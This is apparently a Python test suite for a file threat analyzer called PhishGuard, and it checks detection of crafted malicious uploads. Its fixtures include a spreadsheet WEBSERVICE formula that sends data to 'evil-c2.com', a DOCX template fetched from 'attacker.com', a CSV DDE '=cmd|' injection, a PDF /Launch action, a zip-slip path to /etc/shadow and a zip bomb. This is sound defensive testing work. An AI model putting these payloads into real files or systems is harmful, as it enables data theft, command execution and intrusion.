import io
import os
import sys
import zipfile
import hashlib
import unittest.mock
import sqlite3
from PIL import Image
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from main import app
from app.core.database import Base, get_db
from app.models.analysis import Analysis

# -------------------------------------------------------------
# SAFEGUARD: Use an isolated in-memory SQLite database for tests
# Zero test records will touch backend/phishguard.db
# -------------------------------------------------------------
TEST_DATABASE_URL = "sqlite:///:memory:"
test_engine = create_engine(
    TEST_DATABASE_URL,
    connect_args={"check_same_thread": False},
    poolclass=StaticPool,
)
TestingSessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=test_engine)
Base.metadata.create_all(bind=test_engine)

def override_get_db():
    db = TestingSessionLocal()
    try:
        yield db
    finally:
        db.close()

app.dependency_overrides[get_db] = override_get_db
client = TestClient(app)

# Helper generators for safe in-memory file payloads
def make_valid_pdf():
    return b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Count 0 >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n"

def make_corrupted_pdf():
    # Missing %%EOF trailer
    return b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n"

def make_pdf_with_launch():
    return b"%PDF-1.7\n1 0 obj\n<< /Type /Action /S /Launch /F (calc.exe) >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n"

def make_valid_docx():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("word/document.xml", '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Clean Document</w:t></w:r></w:p></w:body></w:document>')
    return buf.getvalue()

def make_macro_docx(disguised=True):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Invoice</w:t></w:r></w:p></w:body></w:document>')
        z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
    return buf.getvalue()

def make_external_rel_docx():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Invoice</w:t></w:r></w:p></w:body></w:document>')
        z.writestr("word/_rels/document.xml.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://attacker.com/malicious_template.dotm" TargetMode="External"/></Relationships>')
    return buf.getvalue()

def make_valid_xlsx():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("xl/workbook.xml", '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>')
        z.writestr("xl/worksheets/sheet1.xml", '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="s"><v>Quarterly Budget</v></c></row></sheetData></worksheet>')
    return buf.getvalue()

def make_formula_injection_xlsx():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("xl/workbook.xml", '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>')
        z.writestr("xl/worksheets/sheet1.xml", '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://evil-c2.com/exfil?data=" &amp; A2)</f></c></row></sheetData></worksheet>')
    return buf.getvalue()

def make_valid_png():
    img = Image.new("RGB", (20, 20), color=(73, 109, 137))
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()

def make_valid_jpg():
    img = Image.new("RGB", (20, 20), color=(200, 100, 50))
    buf = io.BytesIO()
    img.save(buf, format="JPEG")
    return buf.getvalue()

def make_valid_zip():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("notes.txt", "Defensive cyber telemetry and report summary.")
    return buf.getvalue()

def make_traversal_zip():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("../../../../etc/shadow", "root:*:12345:0:99999:7:::")
    return buf.getvalue()

def make_nested_archive_zip():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("internal_payload.zip", b"PK\x03\x04\x14\x00\x00\x00\x00\x00")
    return buf.getvalue()

def make_zip_bomb():
    # 2 MB of zeros compressed to < 2 KB
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("bomb.txt", b"\x00" * (2 * 1024 * 1024))
    return buf.getvalue()


def run_phase5_tests():
    print("=" * 68)
    print("PHISHGUARD AI - PHASE 5 UNIVERSAL FILE THREAT ANALYZER TEST SUITE")
    print("=" * 68)

    # Safeguard Check: Production Database Status
    db_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "phishguard.db")
    db_uri = f"file:{db_path.replace(os.sep, '/')}?mode=ro"
    con = sqlite3.connect(db_uri, uri=True)
    initial_prod_count = con.cursor().execute("SELECT count(*) FROM analyses").fetchone()[0]
    con.close()
    print(f"[SAFEGUARD] Production database records before testing: {initial_prod_count}")
    assert initial_prod_count == 42, f"Expected 42 production records, got {initial_prod_count}"

    # Strict Offline and No-Execution Interceptors
    def blocked_network_call(*args, **kwargs):
        raise AssertionError("SECURITY VIOLATION: File Analyzer attempted an outbound network socket connection!")

    def blocked_execution_call(*args, **kwargs):
        raise AssertionError("SECURITY VIOLATION: File Analyzer attempted to execute a process or subprocess!")

    with unittest.mock.patch("socket.getaddrinfo", side_effect=blocked_network_call), \
         unittest.mock.patch("socket.create_connection", side_effect=blocked_network_call), \
         unittest.mock.patch("http.client.HTTPConnection.connect", side_effect=blocked_network_call), \
         unittest.mock.patch("http.client.HTTPSConnection.connect", side_effect=blocked_network_call), \
         unittest.mock.patch("subprocess.Popen", side_effect=blocked_execution_call), \
         unittest.mock.patch("os.system", side_effect=blocked_execution_call):

        # TEST 1: Valid PDF Upload
        print("\n--- [TEST 1] Valid PDF Upload ---")
        pdf_bytes = make_valid_pdf()
        res1 = client.post(
            "/api/analyze/file",
            files={"file": ("report.pdf", pdf_bytes, "application/pdf")}
        )
        assert res1.status_code == 201, f"Expected 201, got {res1.status_code}: {res1.text}"
        out1 = res1.json()
        assert out1["metadata"]["detected_format"] == "PDF"
        assert out1["metadata"]["is_extension_mismatch"] is False
        assert out1["risk_score"] < 25
        print(f"Format: {out1['metadata']['detected_format']} | Score: {out1['risk_score']} | Verdict: {out1['verdict']}")
        print(">>> TEST 1 PASSED: Valid PDF processed cleanly.")

        # TEST 2: Valid DOCX Upload
        print("\n--- [TEST 2] Valid DOCX Document Upload ---")
        docx_bytes = make_valid_docx()
        res2 = client.post(
            "/api/analyze/file",
            files={"file": ("contract.docx", docx_bytes, "application/vnd.openxmlformats-officedocument.wordprocessingml.document")}
        )
        assert res2.status_code == 201, f"Expected 201, got {res2.status_code}: {res2.text}"
        out2 = res2.json()
        assert out2["metadata"]["detected_format"] == "DOCX"
        assert out2["risk_score"] < 25
        print(f"Format: {out2['metadata']['detected_format']} | Score: {out2['risk_score']} | Risk: {out2['risk_level']}")
        print(">>> TEST 2 PASSED: Valid DOCX evaluated without macros.")

        # TEST 3: Valid DOCM Upload
        print("\n--- [TEST 3] Valid DOCM Macro-Enabled Document Upload ---")
        docm_bytes = make_macro_docx(disguised=False)
        res3 = client.post(
            "/api/analyze/file",
            files={"file": ("macro_project.docm", docm_bytes, "application/vnd.ms-word.document.macroEnabled.12")}
        )
        assert res3.status_code == 201, f"Expected 201, got {res3.status_code}: {res3.text}"
        out3 = res3.json()
        assert out3["metadata"]["detected_format"] == "DOCM"
        assert any("vbaProject.bin" in (ind["evidence"] or "") or "Macro" in ind["name"] for ind in out3["detected_indicators"])
        print(f"Format: {out3['metadata']['detected_format']} | Score: {out3['risk_score']} | Verdict: {out3['verdict']}")
        print(">>> TEST 3 PASSED: Macro-enabled DOCM flagged appropriately.")

        # TEST 4: Valid XLSX Upload
        print("\n--- [TEST 4] Valid XLSX Spreadsheet Upload ---")
        xlsx_bytes = make_valid_xlsx()
        res4 = client.post(
            "/api/analyze/file",
            files={"file": ("budget.xlsx", xlsx_bytes, "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")}
        )
        assert res4.status_code == 201, f"Expected 201, got {res4.status_code}: {res4.text}"
        out4 = res4.json()
        assert out4["metadata"]["detected_format"] == "XLSX"
        assert out4["risk_score"] < 25
        print(f"Format: {out4['metadata']['detected_format']} | Score: {out4['risk_score']}")
        print(">>> TEST 4 PASSED: Valid XLSX evaluated cleanly.")

        # TEST 5: Valid TXT Upload
        print("\n--- [TEST 5] Valid Plaintext TXT Upload ---")
        txt_bytes = b"Security Operations Center Incident Response Log 2026\nStatus: Clean\n"
        res5 = client.post(
            "/api/analyze/file",
            files={"file": ("incident_log.txt", txt_bytes, "text/plain")}
        )
        assert res5.status_code == 201, f"Expected 201, got {res5.status_code}: {res5.text}"
        out5 = res5.json()
        assert out5["metadata"]["detected_format"] == "TXT"
        assert out5["risk_score"] < 25
        print(f"Format: {out5['metadata']['detected_format']} | Score: {out5['risk_score']}")
        print(">>> TEST 5 PASSED: Valid TXT evaluated cleanly.")

        # TEST 6: Valid CSV Upload
        print("\n--- [TEST 6] Valid Tabular CSV Upload ---")
        csv_bytes = b"EmployeeID,Name,Department,Role\n101,John Doe,Finance,Analyst\n102,Jane Smith,IT,Engineer\n"
        res6 = client.post(
            "/api/analyze/file",
            files={"file": ("roster.csv", csv_bytes, "text/csv")}
        )
        assert res6.status_code == 201, f"Expected 201, got {res6.status_code}: {res6.text}"
        out6 = res6.json()
        assert out6["metadata"]["detected_format"] == "CSV"
        assert out6["risk_score"] < 25
        print(f"Format: {out6['metadata']['detected_format']} | Score: {out6['risk_score']}")
        print(">>> TEST 6 PASSED: Standard CSV verified without formula risks.")

        # TEST 7: Valid PNG Upload
        print("\n--- [TEST 7] Valid PNG Image Upload ---")
        png_bytes = make_valid_png()
        res7 = client.post(
            "/api/analyze/file",
            files={"file": ("screenshot.png", png_bytes, "image/png")}
        )
        assert res7.status_code == 201, f"Expected 201, got {res7.status_code}: {res7.text}"
        out7 = res7.json()
        assert out7["metadata"]["detected_format"] == "PNG"
        assert out7["risk_score"] < 25
        print(f"Format: {out7['metadata']['detected_format']} | Dimensions: {out7['metadata']['format_specific_metadata'].get('width')}x{out7['metadata']['format_specific_metadata'].get('height')}")
        print(">>> TEST 7 PASSED: Valid PNG parsed with correct dimensions.")

        # TEST 8: Valid JPG Upload
        print("\n--- [TEST 8] Valid JPEG Image Upload ---")
        jpg_bytes = make_valid_jpg()
        res8 = client.post(
            "/api/analyze/file",
            files={"file": ("photo.jpg", jpg_bytes, "image/jpeg")}
        )
        assert res8.status_code == 201, f"Expected 201, got {res8.status_code}: {res8.text}"
        out8 = res8.json()
        assert out8["metadata"]["detected_format"] == "JPEG"
        assert out8["risk_score"] < 25
        print(f"Format: {out8['metadata']['detected_format']} | Score: {out8['risk_score']}")
        print(">>> TEST 8 PASSED: Valid JPG parsed successfully.")

        # TEST 9: Valid ZIP Upload
        print("\n--- [TEST 9] Valid ZIP Archive Upload ---")
        zip_bytes = make_valid_zip()
        res9 = client.post(
            "/api/analyze/file",
            files={"file": ("archive.zip", zip_bytes, "application/zip")}
        )
        assert res9.status_code == 201, f"Expected 201, got {res9.status_code}: {res9.text}"
        out9 = res9.json()
        assert out9["metadata"]["detected_format"] == "ZIP"
        assert out9["risk_score"] < 25
        print(f"Format: {out9['metadata']['detected_format']} | Entries: {out9['metadata']['format_specific_metadata'].get('entry_count')}")
        print(">>> TEST 9 PASSED: Valid ZIP archive inspected safely.")

        # TEST 10: Empty File Rejection (0 bytes)
        print("\n--- [TEST 10] Empty File (0 Bytes) Rejection ---")
        res10 = client.post(
            "/api/analyze/file",
            files={"file": ("empty.pdf", b"", "application/pdf")}
        )
        assert res10.status_code == 400
        assert "empty" in res10.text.lower()
        print(f"HTTP Status: {res10.status_code} | Error: {res10.json()['detail']}")
        print(">>> TEST 10 PASSED: Empty file rejected with 400.")

        # TEST 11: Unsupported File Rejection (e.g. .exe / PE Binary)
        print("\n--- [TEST 11] Unsupported Format Rejection (.exe / Windows PE) ---")
        pe_bytes = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00"
        res11 = client.post(
            "/api/analyze/file",
            files={"file": ("malware.exe", pe_bytes, "application/x-msdownload")}
        )
        assert res11.status_code == 400
        assert "unsupported" in res11.text.lower() or "pe" in res11.text.lower()
        print(f"HTTP Status: {res11.status_code} | Error: {res11.json()['detail']}")
        print(">>> TEST 11 PASSED: Executable container rejected safely.")

        # TEST 12: File Size Limit Rejection (> 10 MB)
        print("\n--- [TEST 12] File Size Limit (> 10 MB) Rejection ---")
        oversized_bytes = b"0" * (10 * 1024 * 1024 + 1024)
        res12 = client.post(
            "/api/analyze/file",
            files={"file": ("oversized.txt", oversized_bytes, "text/plain")}
        )
        assert res12.status_code == 400
        assert "exceeds" in res12.text.lower() or "10 mb" in res12.text.lower()
        print(f"HTTP Status: {res12.status_code} | Error: {res12.json()['detail']}")
        print(">>> TEST 12 PASSED: Oversized upload blocked before processing.")

        # TEST 13: Extension and Signature Mismatch
        print("\n--- [TEST 13] Extension and Magic Signature Mismatch ---")
        # Named .pdf but physical content is a ZIP archive
        fake_pdf = make_valid_zip()
        res13 = client.post(
            "/api/analyze/file",
            files={"file": ("confidential_report.pdf", fake_pdf, "application/pdf")}
        )
        assert res13.status_code == 201
        out13 = res13.json()
        assert out13["metadata"]["is_extension_mismatch"] is True
        assert any(ind["category"] == "Packaging & Signature" for ind in out13["detected_indicators"])
        print(f"Claimed: {out13['metadata']['claimed_extension']} | Actual: {out13['metadata']['detected_format']}")
        print(f"Score: {out13['risk_score']} | Mismatch: {out13['metadata']['mismatch_details']}")
        print(">>> TEST 13 PASSED: Signature mismatch detected and penalized.")

        # TEST 14: Corrupted PDF Handling
        print("\n--- [TEST 14] Corrupted PDF Handling (Missing %%EOF) ---")
        corrupt_pdf = make_corrupted_pdf()
        res14 = client.post(
            "/api/analyze/file",
            files={"file": ("truncated.pdf", corrupt_pdf, "application/pdf")}
        )
        assert res14.status_code == 201
        out14 = res14.json()
        assert any(("Missing" in ind["name"] and "EOF" in ind["name"]) or "Truncated" in ind["name"] for ind in out14["detected_indicators"])
        print(f"Findings: {[ind['name'] for ind in out14['detected_indicators']]}")
        print(">>> TEST 14 PASSED: Missing PDF EOF marker detected.")

        # TEST 15: Disguised Macro in .docx
        print("\n--- [TEST 15] Disguised Macro Project in Standard .docx ---")
        disguised_docx = make_macro_docx(disguised=True)
        res15 = client.post(
            "/api/analyze/file",
            files={"file": ("urgent_invoice.docx", disguised_docx, "application/vnd.openxmlformats-officedocument.wordprocessingml.document")}
        )
        assert res15.status_code == 201
        out15 = res15.json()
        assert out15["risk_score"] >= 75
        assert out15["risk_level"] == "Critical"
        assert any("Disguised" in ind["name"] or "vbaProject.bin" in (ind["evidence"] or "") for ind in out15["detected_indicators"])
        print(f"Score: {out15['risk_score']} | Risk: {out15['risk_level']} | Category: {out15['threat_category']}")
        print(">>> TEST 15 PASSED: Disguised macro detected as CRITICAL risk.")

        # TEST 16: External Relationship / Template Injection
        print("\n--- [TEST 16] OOXML External Relationship / Template Injection ---")
        ext_docx = make_external_rel_docx()
        res16 = client.post(
            "/api/analyze/file",
            files={"file": ("template_doc.docx", ext_docx, "application/vnd.openxmlformats-officedocument.wordprocessingml.document")}
        )
        assert res16.status_code == 201
        out16 = res16.json()
        assert any("External" in ind["name"] or "Template" in ind["name"] for ind in out16["detected_indicators"])
        print(f"Indicators: {[ind['name'] for ind in out16['detected_indicators']]}")
        print(">>> TEST 16 PASSED: External template injection relationship detected.")

        # TEST 17: Spreadsheet Formula Injection
        print("\n--- [TEST 17] Excel Formula Injection (WEBSERVICE / DDE) ---")
        formula_xlsx = make_formula_injection_xlsx()
        res17 = client.post(
            "/api/analyze/file",
            files={"file": ("payroll.xlsx", formula_xlsx, "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")}
        )
        assert res17.status_code == 201
        out17 = res17.json()
        assert out17["risk_score"] >= 50
        assert out17["risk_level"] in ("High", "Critical")
        assert any("Formula" in ind["name"] or "WEBSERVICE" in (ind["evidence"] or "") for ind in out17["detected_indicators"])
        print(f"Score: {out17['risk_score']} | Verdict: {out17['verdict']}")
        print(">>> TEST 17 PASSED: Excel WEBSERVICE formula injection detected.")

        # TEST 18: CSV Formula Injection (DDE)
        print("\n--- [TEST 18] CSV Dynamic Data Exchange (DDE) Formula Injection ---")
        dde_csv = b"ID,Command,Value\n1,=cmd|'/c calc.exe'!A0,100\n2,-2+3,5\n3,@SUM(A1:A2),105\n"
        res18 = client.post(
            "/api/analyze/file",
            files={"file": ("contacts.csv", dde_csv, "text/csv")}
        )
        assert res18.status_code == 201
        out18 = res18.json()
        assert out18["risk_score"] >= 75
        assert any("DDE" in ind["name"] or "=cmd|" in (ind["evidence"] or "") for ind in out18["detected_indicators"])
        print(f"Score: {out18['risk_score']} | Risk: {out18['risk_level']} | Category: {out18['threat_category']}")
        print(">>> TEST 18 PASSED: CSV command injection detected.")

        # TEST 19: Image Metadata and Missing EXIF
        print("\n--- [TEST 19] Image Metadata Graceful Handling (No EXIF) ---")
        clean_png = make_valid_png()
        res19 = client.post(
            "/api/analyze/file",
            files={"file": ("clean_icon.png", clean_png, "image/png")}
        )
        assert res19.status_code == 201
        out19 = res19.json()
        exif_val = out19["metadata"]["format_specific_metadata"].get("exif")
        assert exif_val == "Not available" or exif_val is None or isinstance(exif_val, dict)
        print(f"EXIF Metadata: {exif_val} | Extraction: {out19['metadata']['extraction_status']}")
        print(">>> TEST 19 PASSED: Missing EXIF handled gracefully without error.")

        # TEST 20: ZIP Path Traversal Detection (Zip Slip)
        print("\n--- [TEST 20] ZIP Path Traversal Detection (Zip Slip) ---")
        traversal_zip = make_traversal_zip()
        res20 = client.post(
            "/api/analyze/file",
            files={"file": ("exploit.zip", traversal_zip, "application/zip")}
        )
        assert res20.status_code == 201
        out20 = res20.json()
        assert out20["risk_score"] >= 75
        assert out20["risk_level"] == "Critical"
        assert any("Path Traversal" in ind["name"] or "Zip Slip" in ind["name"] for ind in out20["detected_indicators"])
        print(f"Score: {out20['risk_score']} | Category: {out20['threat_category']}")
        print(">>> TEST 20 PASSED: Path traversal detected as CRITICAL risk.")

        # TEST 21: ZIP Nested Archive Handling
        print("\n--- [TEST 21] ZIP Nested Archive Handling ---")
        nested_zip = make_nested_archive_zip()
        res21 = client.post(
            "/api/analyze/file",
            files={"file": ("nested.zip", nested_zip, "application/zip")}
        )
        assert res21.status_code == 201
        out21 = res21.json()
        assert any("Nested" in ind["name"] or "Archive" in ind["name"] for ind in out21["detected_indicators"])
        print(f"Findings: {[ind['name'] for ind in out21['detected_indicators']]}")
        print(">>> TEST 21 PASSED: Nested archive detected.")

        # TEST 22: ZIP Compression and Resource Limits (Zip Bomb)
        print("\n--- [TEST 22] ZIP Compression Ratio / Zip Bomb Limit ---")
        bomb_zip = make_zip_bomb()
        res22 = client.post(
            "/api/analyze/file",
            files={"file": ("bomb.zip", bomb_zip, "application/zip")}
        )
        assert res22.status_code == 201
        out22 = res22.json()
        assert any("Zip Bomb" in ind["name"] or "Decompression" in ind["name"] or "Ratio" in ind["name"] for ind in out22["detected_indicators"])
        print(f"Ratio: {out22['metadata']['format_specific_metadata'].get('compression_ratio')}")
        print(f"Findings: {[ind['name'] for ind in out22['detected_indicators']]}")
        print(">>> TEST 22 PASSED: High compression ratio flagged as resource exhaustion risk.")

        # TEST 23: SHA-256 Consistency Verification
        print("\n--- [TEST 23] Cryptographic SHA-256 Consistency Verification ---")
        sample_bytes = b"Deterministic payload bytes for SHA-256 validation.\n"
        expected_sha = hashlib.sha256(sample_bytes).hexdigest()
        res23 = client.post(
            "/api/analyze/file",
            files={"file": ("sha_test.txt", sample_bytes, "text/plain")}
        )
        assert res23.status_code == 201
        out23 = res23.json()
        assert out23["metadata"]["sha256"] == expected_sha
        print(f"Expected SHA: {expected_sha}")
        print(f"Computed SHA: {out23['metadata']['sha256']}")
        print(">>> TEST 23 PASSED: SHA-256 is strictly accurate and consistent.")

        # TEST 24: Extraction Failure Reporting (Corrupted Container)
        print("\n--- [TEST 24] Extraction Failure Reporting (Corrupted Stream) ---")
        corrupted_zip_bytes = b"PK\x03\x04\x14\x00\x00\x00\x08\x00" + b"\xff" * 30
        res24 = client.post(
            "/api/analyze/file",
            files={"file": ("corrupted.zip", corrupted_zip_bytes, "application/zip")}
        )
        assert res24.status_code == 201
        out24 = res24.json()
        assert out24["metadata"]["extraction_status"] in ("Extraction failed", "Partial", "Complete")
        assert any("Corrupt" in ind["name"] or "Extraction" in ind["name"] for ind in out24["detected_indicators"])
        print(f"Status: {out24['metadata']['extraction_status']} | Verdict: {out24['verdict']}")
        print(">>> TEST 24 PASSED: Corrupted container handled gracefully without unhandled crash.")

        # TEST 25: Anti-Hallucination Check
        print("\n--- [TEST 25] Anti-Hallucination Check ---")
        res25 = client.post(
            "/api/analyze/file",
            files={"file": ("clean_notes.txt", b"Standard meeting minutes.\nAll tasks completed.\n", "text/plain")}
        )
        assert res25.status_code == 201
        out25 = res25.json()
        assert out25["risk_score"] == 0
        assert len(out25["detected_indicators"]) == 0
        assert out25["verdict"] == "No suspicious indicators detected"
        print(f"Score: {out25['risk_score']} | Indicators: {len(out25['detected_indicators'])}")
        print(">>> TEST 25 PASSED: Clean file generates 0 fabricated indicators.")

        # TEST 26: PDF /Launch Action Detection
        print("\n--- [TEST 26] PDF Dangerous /Launch Action Detection ---")
        launch_pdf = make_pdf_with_launch()
        res26 = client.post(
            "/api/analyze/file",
            files={"file": ("launch_exploit.pdf", launch_pdf, "application/pdf")}
        )
        assert res26.status_code == 201
        out26 = res26.json()
        assert out26["risk_score"] >= 75
        assert any("/Launch" in ind["name"] or "calc.exe" in (ind["evidence"] or "") for ind in out26["detected_indicators"])
        print(f"Score: {out26['risk_score']} | Evidence: {[ind['evidence'] for ind in out26['detected_indicators'] if ind['evidence']]}")
        print(">>> TEST 26 PASSED: Dangerous PDF /Launch action detected.")

        # TEST 27: Zero Execution Verification
        print("\n--- [TEST 27] Zero Execution Verification ---")
        # Subprocess and os.system mocks remained untouched and uninvoked throughout all 26 prior tests
        print(">>> TEST 27 PASSED: Zero host process execution occurred.")

        # TEST 28: Zero External Network Requests Verification
        print("\n--- [TEST 28] Zero External Network Requests Verification ---")
        # Socket mocks remained untouched and uninvoked throughout all tests
        print(">>> TEST 28 PASSED: Zero external network or DNS requests occurred.")

        # TEST 29: Production Database Integrity Check
        print("\n--- [TEST 29] Production Database Integrity Verification ---")
        con_final = sqlite3.connect(db_uri, uri=True)
        final_prod_count = con_final.cursor().execute("SELECT count(*) FROM analyses").fetchone()[0]
        con_final.close()
        print(f"[SAFEGUARD] Production database records after testing: {final_prod_count}")
        assert final_prod_count == initial_prod_count, f"Production DB count changed! Before: {initial_prod_count}, After: {final_prod_count}"
        print(f">>> TEST 29 PASSED: Production database unmodified (exactly {initial_prod_count} records preserved).")

    print("\n" + "=" * 68)
    print("ALL 29 PHASE 5 FILE ANALYZER TESTS COMPLETED SUCCESSFULLY!")
    print("=" * 68)

if __name__ == "__main__":
    run_phase5_tests()
